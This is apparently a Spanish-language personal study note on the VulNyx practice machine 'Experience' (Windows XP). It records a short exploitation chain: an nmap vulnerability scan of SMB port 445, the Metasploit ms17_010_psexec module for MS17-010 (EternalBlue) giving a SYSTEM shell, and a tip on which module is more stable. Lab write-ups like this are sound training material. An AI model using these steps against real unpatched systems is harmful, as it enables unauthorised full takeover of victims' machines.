---
tipo: fuente
autor: "VulNyx"
url: "https://vulnyx.com/"
formato: máquina
leido: 
aliases:
  - VulNyx Experience
  - Experience
tags:
  - dominio/explotacion
  - plataforma/windows
---

# @vulnyx-experience

## De qué va

Máquina **Experience** de VulNyx (Windows XP, Fácil). Cadena **SMB → SYSTEM** en un solo paso: **MS17-010 (EternalBlue)**.

## Cadena en una línea

`nmap` → Windows XP con SMB (445) → `--script vuln` marca **MS17-010** (y MS08-067) → `exploit/windows/smb/ms17_010_psexec` → meterpreter **SYSTEM** → `shell` → flags.

## Explotación — MS17-010

> **Técnica:** [[MOC - Explotación]] · [[EternalBlue - MS17-010]] · [[Metasploit]]
>
> 1. `nmap --script vuln -p445` confirma **MS17-010** (CVE-2017-0143) en Windows XP.
> 2. `use exploit/windows/smb/ms17_010_psexec`, `set rhosts ...`, `run` → meterpreter. `getsystem`/`getuid` → ya es `SYSTEM`.
> 3. **Confirma:** `shell` → flags en el escritorio de `bill`.

^explotacion

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[EternalBlue - MS17-010]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnyx-experience`)
- [ ] Candidato a fila de matriz: **CVEs de SMB legacy** (MS17-010 EternalBlue, MS08-067, CVE-2009-3103) por versión de Windows — todos aparecen juntos en `--script vuln` sobre XP/2003/2008.

## Notas

Box de un paso: SMBv1 sin parchear en Windows XP = **EternalBlue** directo a SYSTEM. Valor de referencia mínimo: el reflejo `nmap --script vuln -p445` sobre cualquier Windows viejo, y que `ms17_010_psexec` es más estable que `eternalblue` crudo contra XP.
